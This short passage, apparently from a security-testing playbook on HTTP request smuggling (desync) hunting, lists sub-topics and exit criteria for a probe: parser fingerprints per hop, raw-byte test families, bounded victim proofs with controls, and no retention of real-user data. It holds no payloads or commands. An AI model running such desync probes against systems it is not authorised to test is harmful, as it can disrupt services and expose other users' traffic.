| `coverage-and-stops` | Coverage bookkeeping, stop-rule records, decided vs unexplored |
| `hunting-decision-logic` | Whether this topology deserves a desync probe before budget |

## Exit Criteria

- Parser pair, or its absence, recorded with each hop's fingerprint.
- One family sent as raw bytes, one variable changed, result recorded observed.
- Any queue shift or cache effect has a bounded victim proof and a control.
- No real-user content retained; endpoint unimportant and marked.
- Outcome: finding with five artefacts, clean pass, or blocked with reopen condition.
